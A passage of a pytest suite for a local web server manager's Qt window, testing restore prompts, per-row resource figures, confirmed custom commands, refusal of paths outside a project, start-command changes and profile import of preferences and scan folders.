    assert started == [Path("/srv/a")]


@pytest.mark.parametrize("port", [6006, None])
def test_the_restore_question_calls_no_project_without_a_port_stopped(
    qtbot, built, monkeypatch, port
) -> None:
    """LWSM-1675: with no port the app cannot know, and says so."""
    said: list[str] = []
    window, _ = window_for(
        qtbot, built, [record("a", 5005), record("b", port)], FakeProbe()
    )
    monkeypatch.setattr(
        window, "_ask_long_question", lambda *args, **_kw: said.append(args[2])
    )

    window._offer_restore((Path("/srv/a"), Path("/srv/b")))

    assert len(said) == 1
    assert ("stopped now" in said[0]) is (port is not None)
    assert ("cannot tell" in said[0]) is (port is None)
    assert said[0].endswith("Start them again?")


def test_a_question_raised_with_the_window_hidden_shows_it_first(
    qtbot, built, monkeypatch
) -> None:
    """`design-accessibility.md`: a confirmation raised with the window hidden
    in the tray shows the window before the dialog, so it lands over the list.
    All three questions that can come while it is hidden: Stop all from the
    tray, the restore offer, and a trust prompt a restored start raises."""
    seen: list[tuple[str, bool]] = []

    def asked(what: str, answer: bool) -> Callable[..., bool]:
        def record_visibility(*_args: object) -> bool:
            seen.append((what, window.isVisible()))
            return answer

        return record_visibility

    window, brought = _hidden_in_the_tray(
        qtbot,
        built,
        confirm_stop_all=asked("stop all", False),
        ask_restore=asked("restore", False),
        confirm=asked("trust", False),
    )
    monkeypatch.setattr(window._controller, "stop_all_split", lambda: ([_row("a")], []))

    for ask in (
        window.stop_all,
        lambda: window._offer_restore((Path("/srv/a"),)),
        lambda: window._ask_to_trust(
            Path("/srv/a"), Refusal(resolved="/srv/a/start.sh", argv=("./start.sh",))
        ),
    ):
        ask()
        window.close()

    assert seen == [("stop all", True), ("restore", True), ("trust", True)]
    assert brought == [1, 1, 1]


def test_a_question_with_the_window_on_screen_does_not_bring_it_forward(
    qtbot, built
) -> None:
    window = geometry_window(qtbot, built, two_rows(), ask_restore=lambda *_: False)
    brought: list[int] = []
    window.set_bring_forward(lambda: brought.append(1))

    window._offer_restore((Path("/srv/a"),))

    assert brought == []


# --- LWSM-1556: a running row shows its server's CPU and memory ---------------


def test_every_row_keeps_the_room_so_the_buttons_line_up(qtbot, built) -> None:
    """A stopped row keeps the same room, so starting a server moves nothing."""
    window, controller = window_for(
        qtbot, built, [record("a", 5005), record("b", 6006)], FakeProbe(5005)
    )
    window.show()
    first, second = rows_of(window)
    first.update_from(running_with(controller.rows()[0], FIGURE))
    window._sync_rows()
    qtbot.wait(10)

    assert second._view.usage is None
    assert first.open_button.x() == second.open_button.x()
    for row in (first, second):
        assert row._port.width() >= (row._port.text_width() + row._port.usage_reserve())


def test_the_window_is_never_narrower_than_a_row_with_its_figure(qtbot, built) -> None:
    """The user asked for the window to widen to fit the figure: at its
    minimum width every button is still inside it."""
    window, controller = window_for(
        qtbot,
        built,
        [record("customer-dashboard-frontend-v2", 5005)],
        FakeProbe(5005),
    )
    with qtbot.waitExposed(window):
        window.show()
    row = rows_of(window)[0]
    row.update_from(running_with(controller.rows()[0], FIGURE))
    window.resize(window.minimumSize())
    qtbot.waitUntil(lambda: window.width() == window.minimumWidth(), timeout=2000)

    right = row.open_button.mapTo(window, row.open_button.rect().topRight()).x()
    assert right < window.width()


def test_a_language_change_re_measures_the_figures_room(qtbot, built) -> None:
    """The room is measured from translated words, so a longer translation
    must widen it, or the figure is cut short in that language."""
    from PySide6.QtCore import QCoreApplication, QEvent, QTranslator
    from PySide6.QtWidgets import QApplication

    class Wordy(QTranslator):
        def translate(self, context, sourceText, _disambiguation=None, n=-1) -> str:
            if sourceText == "CPU %1%":
                return "Processor load %1%"
            return sourceText

        def isEmpty(self) -> bool:
            return False

    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))
    row = rows_of(window)[0]
    before = row._port.usage_reserve()
    translator = Wordy()
    app = QCoreApplication.instance()
    assert app.installTranslator(translator)
    try:
        # By hand, as `test_a_translator_installed_later_reaches_an_existing_row`
        # says why.
        QApplication.sendEvent(window, QEvent(QEvent.Type.LanguageChange))

        assert row._port.usage_reserve() > before
    finally:
        app.removeTranslator(translator)


# --- LWSM-1029: custom actions in the row's menu -------------------------------


def _command_window(qtbot, built, tmp_path: Path, answers: list[bool], asked: list):
    """A real supervisor and trust file over a project whose one command marks
    a file, and a window whose question answers from `answers`."""
    from lwsm.stores import TrustStore
    from lwsm.supervisor import Supervisor

    project = tmp_path / "proj"
    project.mkdir()
    (project / "mark.py").write_text(
        "import pathlib\npathlib.Path('ran').write_text('x')\n", encoding="utf-8"
    )
    argv = [sys.executable, "mark.py", "--all"]
    rec = dataclasses.replace(
        record("proj", None),
        path=project,
        actions=(_action_text(label="Mark", kind="run_command", argv=argv),),
    )
    trust_path = tmp_path / "trust.json"
    supervisor = Supervisor(
        FakeProbe(), log_dir=tmp_path / "logs", trust=TrustStore(trust_path)
    )
    controller = ProjectController([rec], FakeProbe(), supervisor)
    built.append(controller)

    def confirm_command(path: Path, shown: tuple[str, ...]) -> bool:
        asked.append(shown)
        return answers.pop(0)

    window = MainWindow(
        controller, Theme.default(), [], confirm_command=confirm_command
    )
    qtbot.addWidget(window)
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()
    return window, controller, supervisor, project, tuple(argv), trust_path


@pytest.mark.integration
def test_an_unconfirmed_command_runs_only_after_run(qtbot, built, tmp_path) -> None:
    """INV-9 of LWSM-1029: Cancel starts nothing and confirms nothing; a
    script changed after confirming asks again; so does a dropped fingerprint."""
    answers: list[bool] = []
    asked: list = []
    window, controller, supervisor, project, argv, trust_path = _command_window(
        qtbot, built, tmp_path, answers, asked
    )
    try:
        entry = _entries(window._rows[project])[0]

        answers.append(False)
        entry.trigger()
        assert asked == [argv]
        assert not (project / "ran").exists()
        assert not trust_path.exists() or "commands" not in json.loads(
            trust_path.read_text()
        )
        assert not supervisor.action_running(project)

        answers.append(True)
        with qtbot.waitSignal(controller.command_finished, timeout=10000):
            entry.trigger()
        assert (project / "ran").exists()
        (project / "ran").unlink()

        # Confirmed: no question the second time.
        with qtbot.waitSignal(controller.command_finished, timeout=10000):
            entry.trigger()
        assert len(asked) == 2
        (project / "ran").unlink()

        # The script's bytes changed: asked again, and Cancel runs nothing.
        (project / "mark.py").write_text(
            "import pathlib\npathlib.Path('ran').write_text('y')\n", encoding="utf-8"
        )
        answers.append(False)
        entry.trigger()
        assert len(asked) == 3
        assert not (project / "ran").exists()

        # trust.json edited to drop every command: asked again at next launch.
        document = json.loads(trust_path.read_text())
        document.pop("commands", None)
        trust_path.write_text(json.dumps(document))
        from lwsm.stores import TrustStore

        supervisor.trust = TrustStore(trust_path)
        answers.append(False)
        entry.trigger()
        assert len(asked) == 4
        assert not (project / "ran").exists()
    finally:
        supervisor.close()


def test_the_command_question_defaults_to_cancel(qtbot, built, monkeypatch) -> None:
    """INV-9 of LWSM-1029: Enter, Escape and closing all mean Cancel."""
    window, _ = window_for(qtbot, built, [record("a", None)], FakeProbe())
    dialog = asked_dialog(
        monkeypatch,
        lambda: window._confirm_command_dialog(Path("/srv/a"), ("python3", "x y.py")),
    )

    assert dialog.reject_button.isDefault()
    assert dialog.reject_button.text() == "&Cancel"
    assert dialog.accept_button.text() == "&Run"
    text = dialog.view.toPlainText()
    assert "python3 'x y.py'" in text
    assert "\n/srv/a\n" in text, "the folder it runs in is not named"


def test_an_open_file_entry_opens_the_resolved_path(qtbot, built, tmp_path) -> None:
    """INV-4 of LWSM-1029, window half: the path opened is the one checked."""
    from PySide6.QtCore import QUrl

    project = tmp_path / "proj"
    (project / "docs").mkdir(parents=True)
    (project / "docs" / "notes.md").write_text("x", encoding="utf-8")
    (project / "notes").symlink_to(project / "docs" / "notes.md")
    rec = dataclasses.replace(
        record("proj", None),
        path=project,
        actions=(_action_text(label="Notes", kind="open_file", path="notes"),),
    )
    opened: list = []
    controller = build_controller(built, [rec], FakeProbe())
    window = MainWindow(
        controller, Theme.default(), [], open_url=lambda url: opened.append(url) or True
    )
    qtbot.addWidget(window)
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()

    _entries(window._rows[project])[0].trigger()

    assert opened == [
        QUrl.fromLocalFile(str((project / "docs" / "notes.md").resolve()))
    ]


def test_a_refused_file_opens_nothing_and_says_why(qtbot, built, tmp_path) -> None:
    """INV-4 of LWSM-1029: a path outside the project is never opened."""
    project = tmp_path / "proj"
    project.mkdir()
    rec = dataclasses.replace(
        record("proj", None),
        path=project,
        actions=(_action_text(label="Out", kind="open_file", path="../x"),),
    )
    (tmp_path / "x").write_text("x", encoding="utf-8")
    opened: list = []
    controller = build_controller(built, [rec], FakeProbe())
    window = MainWindow(
        controller, Theme.default(), [], open_url=lambda url: opened.append(url) or True
    )
    qtbot.addWidget(window)
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()

    _entries(window._rows[project])[0].trigger()

    assert opened == []
    assert "outside the project" in row_error(window, project)


def test_the_longest_socket_path_is_said_in_the_languages_digits(qtbot, built) -> None:
    """LWSM-1672 (24.4). Every other number in the window was."""
    from PySide6.QtCore import QLocale

    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())
    window._ask_socket_path = lambda name, current: "not a path"
    before = QLocale()
    QLocale.setDefault(QLocale(QLocale.Language.Arabic, QLocale.Country.Egypt))
    try:
        window.change_socket_path(rows_of(window)[0]._view.path)
        digits = QLocale().toString(registry.MAX_SOCKET_PATH_BYTES)
        assert f"at most {digits} bytes" in message_of(window)
    finally:
        QLocale.setDefault(before)
    assert digits != "107", "precondition"


def test_a_page_entry_opens_on_the_project_s_port(qtbot, built) -> None:
    """INV-3 of LWSM-1029, on screen: the port is the row's Open port."""
    rec = dataclasses.replace(
        record("a", 5005),
        actions=(
            _action_text(
                label="Admin",
                kind="open_url",
                url="http://localhost/admin",
                with_port=True,
            ),
        ),
    )
    opened: list = []
    controller = build_controller(built, [rec], FakeProbe(5005), managed=[rec.path])
    window = MainWindow(
        controller, Theme.default(), [], open_url=lambda url: opened.append(url) or True
    )
    qtbot.addWidget(window)
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()

    _entries(window._rows[rec.path])[0].trigger()

    assert [url.toString() for url in opened] == ["http://localhost:5005/admin"]


def test_saving_the_window_writes_the_actions_and_confirms_new_commands(
    qtbot, built
) -> None:
    """§ 4.8: Save writes through `_write_records` and confirms what it added."""
    from lwsm import actions as actions_module

    rec = record("a", None)
    new = actions_module.RunCommand("Refresh", ("python3", "refresh.py"))
    controller = build_controller(built, [rec], FakeProbe(), managed=[])
    window = MainWindow(
        controller,
        Theme.default(),
        [],
        edit_actions=lambda path, name, current: (new,),
    )
    qtbot.addWidget(window)

    window.edit_custom_actions(rec.path)

    (saved,) = controller.records()
    assert actions_module.parse(saved.actions)[0].argv == ("python3", "refresh.py")
    trust = controller._supervisor.trust
    assert trust.commands == [
        (rec.path, actions_module.command_fingerprint(rec.path, new.argv))
    ]


def test_saving_a_command_that_names_a_dead_mount_does_not_hang(
    qtbot, built, dead_mount
) -> None:
    """LWSM-1695. It is saved without a yes, so its click says why it cannot run.

    Dies on a fingerprint with no limit."""
    from lwsm import actions as actions_module

    rec = record("a", None)
    argv = ("rsync", "-a", ".", f"{dead_mount.path}/backup")
    controller = build_controller(built, [rec], FakeProbe(), managed=[])
    window = MainWindow(
        controller,
        Theme.default(),
        [],
        edit_actions=lambda _path, _name, _current: (
            actions_module.RunCommand("Copy", argv),
        ),
    )
    qtbot.addWidget(window)

    window.edit_custom_actions(rec.path)

    (saved,) = controller.records()
    assert actions_module.parse(saved.actions)[0].argv == argv
    assert controller._supervisor.trust.commands == []
    assert dead_mount.held == []


def test_one_unsaved_yes_of_several_commands_is_said(qtbot, built, monkeypatch) -> None:
    """LWSM-1672 (17.5). The next command's yes, which was saved, hid it."""
    from lwsm import actions as actions_module

    rec = record("a", None)
    controller = build_controller(built, [rec], FakeProbe(), managed=[])
    new = tuple(
        actions_module.RunCommand(label, ("python3", f"{label}.py"))
        for label in ("first", "second")
    )
    window = MainWindow(
        controller, Theme.default(), [], edit_actions=lambda path, name, current: new
    )
    qtbot.addWidget(window)
    problems = ["the disk is full", None]
    monkeypatch.setattr(
        controller, "confirm_command", lambda path, fingerprint: problems.pop(0)
    )

    window.edit_custom_actions(rec.path)

    assert problems == []
    assert "the disk is full" in window._rows[rec.path]._error.text()


def test_saving_confirms_no_command_the_user_did_not_change(qtbot, built) -> None:
    """§ 4.7 of LWSM-1029: a new label, on a command that came from a hand edit
    or whose script changed since, is not a yes to that command."""
    from lwsm import actions as actions_module

    argv = ["python3", "refresh.py"]
    rec = dataclasses.replace(
        record("a", None),
        actions=(_action_text(label="Old", kind="run_command", argv=argv),),
    )
    renamed = actions_module.RunCommand("New", tuple(argv))
    controller = build_controller(built, [rec], FakeProbe(), managed=[])
    window = MainWindow(
        controller,
        Theme.default(),
        [],
        edit_actions=lambda path, name, current: (renamed,),
    )
    qtbot.addWidget(window)

    window.edit_custom_actions(rec.path)

    (saved,) = controller.records()
    assert actions_module.parse(saved.actions)[0].label == "New"
    assert controller._supervisor.trust.commands == []


@pytest.mark.parametrize("route", ["the question", "the window"])
def test_a_command_s_yes_that_was_not_saved_says_so(
    qtbot, built, tmp_path, route
) -> None:
    """§ 6 of LWSM-1029: as for a launcher, the reason is on the row."""
    from lwsm import actions as actions_module

    window, controller, supervisor, project, argv, trust_path = _command_window(
        qtbot, built, tmp_path, [True], []
    )
    # A folder where the file goes: it cannot be replaced by a file.
    trust_path.mkdir()
    (trust_path / "x").touch()
    try:
        if route == "the question":
            with qtbot.waitSignal(controller.command_finished, timeout=10000):
                _entries(window._rows[project])[0].trigger()
        else:
            new = actions_module.RunCommand("New", ("true",))
            window._edit_actions = lambda path, name, current: (new,)
            window.edit_custom_actions(project)
        said = window._rows[project]._error.text()
        assert "will ask again after the app restarts" in said
    finally:
        supervisor.close()


# --- LWSM-1314: the row menu's Start command… ---------------------------------


@pytest.mark.parametrize(
    ("answer", "override", "message"),
    [
        ("python3 app.py", "python3 app.py", "a uses your command from its next start"),
        ("", None, "a uses its detected command from its next start"),
        (None, "./mine.sh", ""),
    ],
    ids=["your command", "back to detected", "cancelled"],
)
def test_the_menu_sets_the_start_command(
    qtbot, built, tmp_path, monkeypatch, answer, override, message
) -> None:
    """Saved through `_write_records`, so it survives a restart; a changed
    command forgets the start time learned from the old one. Cancel saves
    nothing."""
    saves: list = []
    before = dataclasses.replace(
        record("a", 3000),
        argv=("./start.sh",),
        launcher_override="./mine.sh",
        usual_start_seconds=4,
    )
    window, controller = browser_window(qtbot, built, tmp_path, [before], saves)
    asked: list[ProjectRecord] = []

    def ask(shown: ProjectRecord) -> str | None:
        asked.append(shown)
        return answer

    monkeypatch.setattr(window, "_ask_start_command", ask)
    row_named(window, "a").start_command_action.trigger()

    assert asked == [before]
    after = controller.records()[0]
    assert after.launcher_override == override
    assert message_of(window) == message
    if answer is None:
        assert after == before
        assert not saves
    else:
        assert after.usual_start_seconds is None
        assert saves[-1][1][0].launcher_override == override


def change_login_command(
    qtbot, built, tmp_path, monkeypatch, check, *, login=True, **given
):
    """Give project `a` a new start command; `check` is what a login start
    would then be told. Returns the window, its controller and what was asked."""
    window, controller, saves, asked, trusted = login_window(
        qtbot, built, tmp_path, monkeypatch, check, **given
    )
    controller.set_records(
        [dataclasses.replace(one, start_at_login=login) for one in controller.records()]
    )
    monkeypatch.setattr(window, "_ask_start_command", lambda _record: "python3 new.py")
    row_named(window, "a").start_command_action.trigger()
    changed = controller.records()[0]
    assert changed.launcher_override == "python3 new.py"
    assert changed.start_at_login is login
    assert saves[-1][1][0] == changed
    return window, controller, asked, trusted


NEW_COMMAND = Refusal(
    resolved="/srv/a/new.py", argv=("python3", "new.py"), fingerprint="fp9"
)


def test_a_login_project_s_new_command_is_asked_about_when_saved(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """LWSM-1641. It was asked about at the next Start only, so a login before
    that started nothing."""
    window, _controller, asked, trusted = change_login_command(
        qtbot, built, tmp_path, monkeypatch, NEW_COMMAND
    )

    assert [args[:3] for args in asked] == [
        (Path("/srv/a"), "/srv/a/new.py", ("python3", "new.py"))
    ]
    assert trusted == [(Path("/srv/a"), "fp9")]
    assert row_named(window, "a").login_action.isChecked()
    assert message_of(window) == "a uses your command from its next start"


def test_a_no_to_a_login_project_s_new_command_trusts_nothing(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    window, _controller, asked, trusted = change_login_command(
        qtbot, built, tmp_path, monkeypatch, NEW_COMMAND, answer=False
    )

    assert len(asked) == 1
    assert trusted == []
    assert row_named(window, "a").login_action.isChecked()
    assert message_of(window) == (
        "a will not run its new command when you log in until you press Start "
        "and say yes to it"
    )


def test_a_login_project_s_new_command_is_told_when_the_yes_is_not_saved(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """The login start is a new copy of the app, which knows saved answers only."""
    window, *_ = change_login_command(
        qtbot,
        built,
        tmp_path,
        monkeypatch,
        NEW_COMMAND,
        unsaved="No space left on device",
    )

    error = row_named(window, "a")._error
    assert error is not None and "No space left on device" in error.text()


@pytest.mark.parametrize(
    ("check", "login"),
    [(NEW_COMMAND, False), (None, True)],
    ids=["not at login", "said yes to before"],
)
def test_no_other_new_command_is_asked_about_when_saved(
    qtbot, built, tmp_path, monkeypatch, check, login
) -> None:
    _window, _controller, asked, trusted = change_login_command(
        qtbot, built, tmp_path, monkeypatch, check, login=login
    )

    assert asked == []
    assert trusted == []


def test_a_login_project_s_new_command_that_cannot_start_says_why(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    window, _controller, asked, _trusted = change_login_command(
        qtbot, built, tmp_path, monkeypatch, "a: new.py is unreadable"
    )

    assert asked == []
    error = row_named(window, "a")._error
    assert error is not None and error.text() == "a: new.py is unreadable"


def test_the_start_command_window_is_given_the_detected_and_the_chosen(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """Every other test replaces `_ask_start_command`, so this one reads what
    the modal window is actually handed."""
    shown = dataclasses.replace(
        record("a", 3000),
        argv=("./start.sh",),
        launcher_override="node app.js",
        unit="a.service",
    )
    window, _ = browser_window(qtbot, built, tmp_path, [shown])
    built_with: list[tuple] = []

    class Recording:
        def __init__(self, *args) -> None:
            built_with.append(args[:5])

        def chosen(self) -> str:
            return "node other.js"

    monkeypatch.setattr(mainwindow, "StartCommandDialog", Recording)
    monkeypatch.setattr(
        mainwindow, "_answered", lambda _d: mainwindow.QDialog.DialogCode.Accepted
    )

    assert window._ask_start_command(shown) == "node other.js"
    assert built_with == [
        (shown.path, "a", ("./start.sh",), "node app.js", "a.service")
    ]


# --- LWSM-1558: preferences and scan folders in the profile -------------------


def write_profile_with(tmp_path: Path, projects: list[dict], **extras: object) -> Path:
    profile = tmp_path / "profile.json"
    profile.write_text(
        json.dumps({"schema_version": 1, "projects": projects, **extras}),
        encoding="utf-8",
    )
    return profile


class ExtrasSeams:
    """The question and the apply seam, recording every call.

    The question records rather than failing the test when it should not have
    been asked: it runs inside a menu slot, where an exception is swallowed
    (`docs/claude/traps.md`)."""

    def __init__(self, answers: tuple[bool, ...] = ()) -> None:
        self.answers = list(answers)
        self.asked = 0
        self.applied: list[tuple[profile_module.ProfileExtras, bool]] = []
        self.on_disk: Mapping[str, tuple[str, bool]] | None = None

    def ask(self, _extras: profile_module.ProfileExtras) -> bool:
        self.asked += 1
        return self.answers.pop(0) if self.answers else False

    def apply(
        self,
        extras: profile_module.ProfileExtras,
        use: bool,
        on_disk: Mapping[str, tuple[str, bool]],
    ) -> str:
        self.on_disk = on_disk
        self.applied.append((extras, use))
        return "Extras applied."

    def kwargs(self) -> dict:
        return {
            "confirm_profile_preferences": self.ask,
            "apply_profile_extras": self.apply,
        }


PROFILE_PREFERENCES = {"theme": "graphite", "text_scale": 150}


def test_a_profile_without_extras_imports_as_before(qtbot, built, tmp_path) -> None:
    """LWSM-1558 INV-2. Dies on asking whenever a profile loads, rather than
    when it holds preferences, and on handing the apply seam a 0.7.0 file."""
    seams = ExtrasSeams()
    saves: list = []
    profile = write_profile(tmp_path, [{"path": "/srv/a", "name": "a-from-profile"}])
    window, controller = profile_window(
        qtbot,
        built,
        two_rows(),
        tmp_path,
        to_open=str(profile),
        saves=saves,
        **seams.kwargs(),
    )

    window._import_action.trigger()
    qtbot.waitUntil(lambda: "Import:" in message_of(window), timeout=3000)

    assert controller.records()[0].name == "a-from-profile"
    assert seams.asked == 0
    assert seams.applied == []
    assert "Extras applied." not in message_of(window)


@pytest.mark.parametrize(
    ("extras", "fragment"),
    [
        ({"preferences": {"text_scale": 130}}, "text_scale"),
        ({"preferences": {"geometry": [0, 0, 800, 600]}}, "geometry"),
        ({"scan_roots": ["relative/folder"]}, "relative/folder"),
    ],
    ids=["text_scale", "geometry", "relative"],
)
def test_a_profile_with_refused_extras_imports_nothing(
    qtbot, built, tmp_path, monkeypatch, extras: dict, fragment: str
) -> None:
    """LWSM-1558 INV-4. Dies on reading the extras after the merge starts, or
    on refusing only the extras and importing the projects."""
    merges: list = []
    real = registry.merge_imported

    def recording(stored, imported):
        merges.append(imported)
        return real(stored, imported)

    monkeypatch.setattr(registry, "merge_imported", recording)
    seams = ExtrasSeams()
    saves: list = []
    profile = write_profile_with(
        tmp_path, [{"path": "/srv/a", "name": "a-from-profile"}], **extras
    )
    window, controller = profile_window(
        qtbot,
        built,
        two_rows(),
        tmp_path,
        to_open=str(profile),
        saves=saves,
        **seams.kwargs(),
    )
    before = controller.records()

    window._import_action.trigger()
    for _ in range(3):
        qtbot.wait(20)

    assert merges == []
    assert saves == []
    assert controller.records() == before
    assert seams.asked == 0
    assert seams.applied == []
    assert "Profile not loaded" in message_of(window)
    assert fragment in message_of(window)
    # Nothing is used at all, so no "using the default" (review 2026-12-07 F3).
    assert "using" not in message_of(window)


def test_preferences_change_only_when_the_user_says_yes(qtbot, built, tmp_path) -> None:
    """LWSM-1558 INV-5, the window's half: the answer is asked once per
    import and handed to the apply seam, No first and then Yes. The projects
    import either way; the second import needs no write and still applies."""
    seams = ExtrasSeams(answers=(False, True))
    saves: list = []
    profile = write_profile_with(
        tmp_path,
        [{"path": "/srv/a", "name": "a-from-profile"}],
        preferences=PROFILE_PREFERENCES,
        scan_roots=[str(tmp_path)],
    )
    window, controller = profile_window(
        qtbot,
        built,
        two_rows(),
        tmp_path,
        to_open=str(profile),
        saves=saves,
        **seams.kwargs(),
    )

    window._import_action.trigger()
    qtbot.waitUntil(lambda: len(seams.applied) == 1, timeout=3000)
    assert controller.records()[0].name == "a-from-profile"
    assert "Extras applied." in message_of(window)
    qtbot.waitUntil(window._import_action.isEnabled, timeout=3000)
    window._import_action.trigger()
    qtbot.waitUntil(lambda: len(seams.applied) == 2, timeout=3000)

    assert seams.asked == 2
    assert [use for _, use in seams.applied] == [False, True]
    extras = seams.applied[0][0]
    assert extras.preferences == {"theme": "graphite", "text_scale": 150}
    assert extras.scan_roots == (tmp_path,)


def test_a_profile_with_folders_only_asks_nothing(qtbot, built, tmp_path) -> None:
    """The question is about preferences, so a profile with none asks nothing,
    and its folders still reach the apply seam."""
    seams = ExtrasSeams()
    profile = write_profile_with(
        tmp_path, [{"path": "/srv/a", "name": "a"}], scan_roots=[str(tmp_path)]
    )
    window, _ = profile_window(
        qtbot, built, two_rows(), tmp_path, to_open=str(profile), **seams.kwargs()
    )

    window._import_action.trigger()
    qtbot.waitUntil(lambda: len(seams.applied) == 1, timeout=3000)

    assert seams.asked == 0
    assert seams.applied[0][1] is False
    assert seams.on_disk is not None
    assert seams.on_disk[str(tmp_path)] == (str(tmp_path.resolve()), True)


def test_an_import_asks_for_its_folders_off_the_window_s_thread(
    qtbot, built, tmp_path, dead_mount, monkeypatch
) -> None:
    """LWSM-1638. The window waited there itself, two seconds and no more, so a
    folder on a sleeping disk was left out. It answers clicks meanwhile."""
    monkeypatch.setattr(profile_module, "FOLDER_SECONDS", 0.5, raising=False)
    seams = ExtrasSeams()
    sites = f"{dead_mount.path}/sites"
    profile = write_profile_with(
        tmp_path, [{"path": "/srv/a", "name": "a"}], scan_roots=[sites]
    )
    window, _ = profile_window(
        qtbot, built, two_rows(), tmp_path, to_open=str(profile), **seams.kwargs()
    )
    ticks: list[None] = []
    timer = QTimer(window)
    timer.timeout.connect(lambda: ticks.append(None))
    timer.start(20)

    window._import_action.trigger()
    qtbot.waitUntil(lambda: len(seams.applied) == 1, timeout=5000)

    assert seams.on_disk is not None
    assert sites not in seams.on_disk
    assert len(ticks) > 5
    assert dead_mount.held == []


def test_closing_the_window_during_the_question_abandons_the_import(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """Spec § 6: the import is abandoned before the merge starts."""
    merges: list = []
    monkeypatch.setattr(
        registry, "merge_imported", lambda stored, imported: merges.append(imported)
    )
    profile = write_profile_with(
        tmp_path, [{"path": "/srv/a", "name": "a"}], preferences=PROFILE_PREFERENCES
    )
    applied: list = []

    def closing(_extras) -> bool:
        window.shutdown()
        return True

    window, _ = profile_window(
        qtbot,
        built,
        two_rows(),
        tmp_path,
        to_open=str(profile),
        confirm_profile_preferences=closing,
        apply_profile_extras=lambda extras, use, on_disk: applied.append(use) or "",
    )

    window._import_action.trigger()
    for _ in range(3):
        qtbot.wait(20)

    assert merges == []
    assert applied == []


def test_extras_are_not_applied_when_the_merge_fails(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """LWSM-1558 INV-8, through `_on_import_failed`."""

    def broken(_stored, _imported):
        raise OSError("the share went away")

    monkeypatch.setattr(registry, "merge_imported", broken)
    seams = ExtrasSeams(answers=(True,))
    profile = write_profile_with(
        tmp_path, [{"path": "/srv/a", "name": "a"}], preferences=PROFILE_PREFERENCES
    )
    window, _ = profile_window(
        qtbot, built, two_rows(), tmp_path, to_open=str(profile), **seams.kwargs()
    )

    window._import_action.trigger()
    qtbot.waitUntil(lambda: "Profile not loaded" in message_of(window), timeout=3000)

    assert seams.applied == []


def test_extras_are_not_applied_when_applying_the_merge_raises(
    qtbot, built, tmp_path
) -> None:
    """LWSM-1558 INV-8, an `_apply_merge` that raises."""
    seams = ExtrasSeams(answers=(True,))
    profile = write_profile_with(
        tmp_path, [{"path": "/srv/a", "name": "a"}], preferences=PROFILE_PREFERENCES
    )
    window, _ = profile_window(
        qtbot, built, two_rows(), tmp_path, to_open=str(profile), **seams.kwargs()
    )

    def boom(*_args, **_kwargs):
        raise ValueError("merge exploded")

    window._apply_merge = boom

    window._import_action.trigger()
    qtbot.waitUntil(lambda: "merge exploded" in message_of(window), timeout=3000)

    assert seams.applied == []


def test_extras_are_not_applied_when_the_project_list_save_is_refused(
    qtbot, built, tmp_path
) -> None:
    """LWSM-1558 INV-8, a refused save: `_write_records` catches it and
    returns only a message, so it must also say the save was refused."""
    seams = ExtrasSeams(answers=(True,))
    profile = write_profile_with(
        tmp_path,
        [{"path": "/srv/a", "name": "a-from-profile"}],
        preferences=PROFILE_PREFERENCES,
    )
    window, _ = profile_window(
        qtbot,
        built,
        two_rows(),
        tmp_path,
        to_open=str(profile),
        save_raises=registry.RegistryError("the disk is full"),
        **seams.kwargs(),
    )

    window._import_action.trigger()
    qtbot.waitUntil(lambda: "the disk is full" in message_of(window), timeout=3000)

    assert seams.applied == []


def test_export_writes_what_the_extras_seam_gives(qtbot, built, tmp_path) -> None:
    """Spec § 4.4: the two keys come from the `profile_extras` seam."""
    saved = tmp_path / "saved.json"
    pairs = profile_module.extras_payload(
        dataclasses.replace(Settings(), theme="graphite"), (tmp_path,)
    )
    window, _ = profile_window(
        qtbot,
        built,
        two_rows(),
        tmp_path,
        to_save=str(saved),
        profile_extras=lambda: pairs,
    )

    window._export_action.trigger()

    document = json.loads(saved.read_text(encoding="utf-8"))
    assert document["preferences"]["theme"] == "graphite"
    assert document["scan_roots"] == [str(tmp_path)]


def test_an_export_refused_by_the_extras_seam_says_so(qtbot, built, tmp_path) -> None:
    saved = tmp_path / "saved.json"

    def too_many():
        raise registry.RegistryError("not exporting 65 scan folders")

    window, _ = profile_window(
        qtbot, built, two_rows(), tmp_path, to_save=str(saved), profile_extras=too_many
    )

    window._export_action.trigger()

    assert not saved.exists()
    assert "65 scan folders" in message_of(window)


def test_a_refused_project_list_save_says_the_extras_were_not_applied(
    qtbot, built, tmp_path
) -> None:
    """Review 2026-12-07 F5: the preferences the user said yes to did not
    load either, and the message says so rather than leaving it to inference."""
    seams = ExtrasSeams(answers=(True,))
    profile = write_profile_with(
        tmp_path,
        [{"path": "/srv/a", "name": "a-from-profile"}],
        preferences=PROFILE_PREFERENCES,
    )
    window, _ = profile_window(
        qtbot,
        built,
        two_rows(),
        tmp_path,
        to_open=str(profile),
        save_raises=registry.RegistryError("the disk is full"),
        **seams.kwargs(),
    )

    window._import_action.trigger()
    qtbot.waitUntil(lambda: "the disk is full" in message_of(window), timeout=3000)

    assert seams.applied == []
    assert "preferences and scan folders were not applied" in message_of(window)


def test_a_merge_begun_during_the_question_says_the_import_did_not_run(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """Review 2026-12-07 F5: a Yes dropped because a merge began while the
    question was open is said, not silent."""
    merges: list = []
    monkeypatch.setattr(
        registry, "merge_imported", lambda stored, imported: merges.append(imported)
    )
    profile = write_profile_with(
        tmp_path, [{"path": "/srv/a", "name": "a"}], preferences=PROFILE_PREFERENCES
    )
    applied: list = []

    def busy(_extras) -> bool:
        window._rescan_in_flight = True
        return True

    window, _ = profile_window(
        qtbot,
        built,
        two_rows(),
        tmp_path,
        to_open=str(profile),
        confirm_profile_preferences=busy,
        apply_profile_extras=lambda extras, use, on_disk: applied.append(use) or "",
    )

    try:
        window._import_action.trigger()
        message = message_of(window)
    finally:
        window._rescan_in_flight = False

    assert merges == []
    assert applied == []
